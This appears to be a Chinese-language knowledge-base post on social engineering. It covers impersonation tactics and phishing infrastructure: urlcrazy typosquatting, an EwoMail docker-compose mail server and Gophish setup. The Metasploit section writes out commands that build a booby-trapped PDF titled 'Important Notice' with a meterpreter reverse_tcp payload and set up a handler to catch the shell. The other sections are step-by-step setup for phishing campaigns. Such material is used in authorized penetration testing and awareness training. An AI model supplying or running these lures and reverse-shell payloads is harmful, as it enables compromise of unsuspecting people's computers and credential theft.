---
id: 1333
title: 社会工程
date: 2026-01-12
tags: [工具实战, 社会工程, 2026]
status: published
author: K4
cover: null
---

社会工程学（Social Engineering）是一种通过对受害者心理弱点、本能反应、好奇心、信任、贪婪等心理陷阱进行诸如欺骗、伤害等危害手段。 社会工程学攻击在近年来的一些网络入侵事件中起到了很大的作用，对企业信息安全有很大的威胁性。

社会工程学的经典技术：

```
一．  直接索取：直接向目标人员索取所需信息

二．  个人冒充： 
1. 重要人物冒充 — 假装是部门的高级主管，要求工作人员提供所需信息
2. 求助职员冒充 — 假装是需要帮助的职员，请求工作人员帮助解决网络问题，借以获得所需信息
3. 技术支持冒充 — 假装是正在处理网络问题的技术支持人员，要求获得所需信息以解决问题

三．  反向社会工程
定义： 迫使目标人员反过来向攻击者求助的手段
步骤： 
破坏 (Sabotage) — 对目标系统获得简单权限后，留下错误信息，使用户注意到信息，并尝试获得帮助
推销 (Marketing) — 利用推销确保用户能够向攻击者求助，比如冒充是系统维护公司，或者在错误信息 里留下求助电话号码
支持 (Support) — 攻击者帮助用户解决系统问题，在用户不察觉的情况下，并进一步获得所需信息

四．  邮件利用
木马植入：在欺骗性信件内加入木马或病毒
群发诱导：欺骗接收者将邮件群发给所有朋友和同事
```

社会工程学的一些思考：

```
人与人的交互分为近身与远程
社工技巧:
面对面：
     衣着  手势  面部表情  动作
电话：
     语气  
邮件：
     措辞
```

人性的弱点或许用佛家的话语来概述：

```
贪嗔痴出处于佛教，三毒，又称三垢、三火。此三毒残害身心，使人沉沦于生死轮回，为恶之根源，故又称三不善根。
（1）贪，对顺的境界起贪爱，非得到不可，否则，心不甘，情不愿。
（2）嗔，对逆的境界生嗔恨，没称心如意就发脾气，不理智，意气用事。
（3）痴，不明白事理，是非不明，善恶不分，颠倒妄取，起诸邪行。
```

# 2 工具

## 2.1 msf

通过metasploit也同样可生成恶意文件。

```
use exploit/windows/fileformat/adobe_cooltype_sing
set payload windows/meterpreter/reverse_tcp
set lhost 192.168.0.20
set lport 4444
set filename 重要通知.pdf
run
use exploit/multi/handler 
set payload windows/meterpreter/reverse_tcp
set lhost 192.168.0.20
set lport 4444
exploit
待电脑打开恶意文件后，将会传回meterpreter
```

## 2.2 Maltego

Maltego是一个交互式数据挖掘工具，它为链接分析呈现有向图。 该工具用于在线调查，以发现互联网上各种来源的信息片段之间的关系。



# 3 时尚版解决方案

## 3.1 钓鱼解决方案A

### Urlcrazy

urlcrazy是一个基于Ruby的工具,允许您生成和测试域拼写错误和变体,以检测和执行拼写错误,URL劫持,网络钓鱼和企业间谍活动。


### EwoMail

EwoMail是基于Linux的开源邮件服务器，支持一键搭建，集成了众多优秀稳定的组件，是一个快速部署、简单高效、安全稳定的邮件解决方案，支持电脑和手机的客户端，适合个人或邮箱功能需求少的企业。

#### 搭建

前期准备一个国外域名，国外云主机，需要提前向云主机厂商申请开放25端口。

```
国外域名 https://hpanel.hostinger.com/
```


docker安装emomail

- docker-compose方式，配置文件：mail.zywvvd.com替换成自己的邮件域名
- vi docker-compose.yml
- docker-compose up -d 后台启动
- 开放端口 25，143，8010，80，993，587，110，995

```yaml
mail:
   image: bestwu/ewomail
   hostname: mail.zywvvd.com
   container_name: ewomail
   restart: always
   ports:
     - "25:25"
     - "143:143"
     - "587:587"
     - "993:993"
     - "109:109"
     - "110:110"
     - "465:465"
     - "995:995"
     - "80:80"
     - "8010:8080"
   volumes:
     - ./mysql:/ewomail/mysql/data
     - ./vmail:/ewomail/mail
     - ./rainloop:/ewomail/www/rainloop/data
     - ./ssl/certs/:/etc/ssl/certs/
     - ./ssl/private/:/etc/ssl/private/
     - ./ssl/dkim/:/ewomail/dkim/
```

前往域名接管商配置域名以及iP对应

配置防垃圾邮件

- 在[宿主机](https://cloud.tencent.com/product/cdh?from_column=20065&from=20065)执行命令

```javascript
docker exec ewomail amavisd showkeys
```

复制

- 以如下返回结果为例：


点此跳转http://www.ewomail.com/list-20.html，整理dmki



```
ip?admin #rainloop管理口
ip:8010 #邮件管理后台
ip   #邮件登录口
```

### Zoho

Zoho提供50多款企业SaaS软件及云计算应用,提供免费5用户的邮箱服务。

https://www.zoho.com.cn/mail/help/login-to-zoho.html



## 3.2 钓鱼解决方案B

Gophish是一个为企业和渗透测试人员设计的开源钓鱼工具包。它提供了快速轻松地设置和执行网络钓鱼服务和安全意识培训的能力。(https://github.com/gophish/gophish)

邮件推送（DirectMail）是款简单高效的电子邮件群发服务

HTTrack用于整站抓取做镜像或者仿站


### 搭建

腾讯云邮件推送帮助文档，按照帮助在域名接管商进行配置。

https://cloud.tencent.com/document/product/1288/60652


新建发送地址


安装运行gophish

官网地址https://github.com/gophish/gophish/releases


下载相应版本进行安装运行，账号admin，密码在第一次运行时会提供。


配置gophish

首先配置Sending Profiles配置发件箱、smtp[服务器](https://cloud.tencent.com/act/pro/promotion-cvm?from_column=20065&from=20065)信息


测试发送。


配置钓鱼邮件


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
